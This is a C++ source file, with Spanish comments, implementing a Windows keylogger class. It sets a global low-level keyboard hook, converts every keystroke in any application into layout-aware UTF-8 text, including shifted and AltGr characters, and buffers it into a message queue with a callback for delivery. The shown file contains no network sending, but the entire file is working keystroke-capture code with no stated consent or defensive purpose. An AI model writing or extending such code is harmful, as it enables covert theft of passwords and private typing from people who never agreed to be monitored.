#include "KeyLogger.h"
#include <cstring>

// Variable estática para callback desde hook
static KeyLogger* g_keyLoggerInstance = nullptr;

namespace {
    constexpr size_t kFlushBytes = 1500;

    // Ajusta el estado del teclado con el estado asíncrono real: en el callback
    // del hook GetKeyboardState no siempre refleja los modificadores pulsados.
    void RefreshModifiers(BYTE* state) {
        struct { int vk; int idx; } mods[] = {
            { VK_SHIFT, VK_SHIFT }, { VK_LSHIFT, VK_LSHIFT }, { VK_RSHIFT, VK_RSHIFT },
            { VK_CONTROL, VK_CONTROL }, { VK_LCONTROL, VK_LCONTROL }, { VK_RCONTROL, VK_RCONTROL },
            { VK_MENU, VK_MENU }, { VK_LMENU, VK_LMENU }, { VK_RMENU, VK_RMENU },
        };
        for (const auto& m : mods) {
            if (GetAsyncKeyState(m.vk) & 0x8000) {
                state[m.idx] |= 0x80;
            }
        }
    }
}

KeyLogger::KeyLogger() : keyboardHook(NULL), totalKeys(0) {
    g_keyLoggerInstance = this;
}

KeyLogger::~KeyLogger() {
    if (keyboardHook) {
        UnhookWindowsHookEx(keyboardHook);
    }
    g_keyLoggerInstance = nullptr;
}

bool KeyLogger::Initialize() {
    keyboardHook = SetWindowsHookEx(WH_KEYBOARD_LL, KeyboardProcStatic,
        GetModuleHandle(NULL), 0);
    return keyboardHook != NULL;
}

void KeyLogger::SetCallback(std::function<void(const std::string&)> callback) {
    onMessageCallback = callback;
}

std::string KeyLogger::GetNextMessage() {
    std::lock_guard<std::mutex> lock(queueMutex);
    if (!messageQueue.empty()) {
        std::string msg = messageQueue.front();
        messageQueue.pop();
        return msg;
    }
    return "";
}

std::string KeyLogger::PeekNextMessage() {
    std::lock_guard<std::mutex> lock(queueMutex);
    return messageQueue.empty() ? std::string() : messageQueue.front();
}

std::vector<std::string> KeyLogger::PeekMessages(size_t max) {
    std::lock_guard<std::mutex> lock(queueMutex);
    std::vector<std::string> out;
    std::queue<std::string> copy = messageQueue;
    while (!copy.empty() && out.size() < max) {
        out.push_back(copy.front());
        copy.pop();
    }
    return out;
}

void KeyLogger::PopMessage() {
    PopMessages(1);
}

void KeyLogger::PopMessages(size_t count) {
    std::lock_guard<std::mutex> lock(queueMutex);
    while (!messageQueue.empty() && count > 0) {
        messageQueue.pop();
        --count;
    }
}

size_t KeyLogger::GetTotalKeys() const {
    return totalKeys.load();
}

void KeyLogger::ClearBuffer() {
    buffer.clear();
}

LRESULT CALLBACK KeyLogger::KeyboardProcStatic(int nCode, WPARAM wParam, LPARAM lParam) {
    if (g_keyLoggerInstance) {
        return g_keyLoggerInstance->KeyboardProc(nCode, wParam, lParam);
    }
    return CallNextHookEx(NULL, nCode, wParam, lParam);
}

LRESULT KeyLogger::KeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    // WM_SYSKEYDOWN cubre Alt+tecla; antes se perdían esas combinaciones.
    if (nCode == HC_ACTION && (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN)) {
        KBDLLHOOKSTRUCT* kbd = (KBDLLHOOKSTRUCT*)lParam;
        ProcessKey(kbd->vkCode);
    }
    return CallNextHookEx(NULL, nCode, wParam, lParam);
}

void KeyLogger::ProcessKey(DWORD vkCode) {
    std::string keyStr = VkCodeToString(vkCode);
    if (keyStr.empty()) {
        return;
    }

    buffer += keyStr;

    if (buffer.size() >= kFlushBytes || keyStr == "\n") {
        std::lock_guard<std::mutex> lock(queueMutex);
        totalKeys += buffer.size();
        messageQueue.push(buffer);

        if (onMessageCallback) {
            onMessageCallback(buffer);
        }

        buffer.clear();
    }
}

std::string KeyLogger::VkCodeToString(DWORD vkCode) {
    // Teclas sin representación de texto: se marcan para que el log sea legible.
    switch (vkCode) {
    case VK_RETURN: return "\n";
    case VK_BACK:   return "[BKS]";
    case VK_TAB:    return "[TAB]";
    case VK_ESCAPE: return "[ESC]";
    case VK_SPACE:  return " ";
    case VK_SHIFT: case VK_LSHIFT: case VK_RSHIFT: return "[SHIFT]";
    case VK_CONTROL: case VK_LCONTROL: case VK_RCONTROL: return "[CTRL]";
    case VK_MENU: case VK_LMENU: case VK_RMENU: return "[ALT]";
    case VK_LWIN: case VK_RWIN: return "[WIN]";
    case VK_CAPITAL: return "[CAPS]";
    case VK_UP: return "[UP]";
    case VK_DOWN: return "[DOWN]";
    case VK_LEFT: return "[LEFT]";
    case VK_RIGHT: return "[RIGHT]";
    default: break;
    }

    // MapVirtualKeyA(vk, MAPVK_VK_TO_CHAR) devolvía siempre el carácter sin
    // Shift: se perdían mayúsculas, símbolos y AltGr. ToUnicodeEx usa el layout
    // activo y el estado real del teclado.
    BYTE state[256] = {0};
    if (!GetKeyboardState(state)) {
        return "";
    }
    RefreshModifiers(state);

    const HWND foreground = GetForegroundWindow();
    const DWORD threadId = foreground ? GetWindowThreadProcessId(foreground, NULL)
                                      : GetCurrentThreadId();
    const HKL layout = GetKeyboardLayout(threadId);
    const UINT scanCode = MapVirtualKeyExA(vkCode, MAPVK_VK_TO_VSC, layout);

    WCHAR utf16[8] = {0};
    // 0x4 evita que las "dead keys" (acentos) alteren el estado global.
    const int chars = ToUnicodeEx(vkCode, scanCode, state, utf16, 8, 0x4, layout);
    if (chars <= 0) {
        return "";  // dead key o tecla sin traducción
    }

    char utf8[32] = {0};
    const int bytes = WideCharToMultiByte(CP_UTF8, 0, utf16, chars,
                                          utf8, static_cast<int>(sizeof(utf8)) - 1,
                                          NULL, NULL);
    if (bytes <= 0) {
        return "";
    }

    std::string text(utf8, bytes);

    // Ctrl+tecla produce caracteres de control: no aportan al log.
    for (unsigned char c : text) {
        if (c < 0x20) {
            return "";
        }
    }

    return text;
}
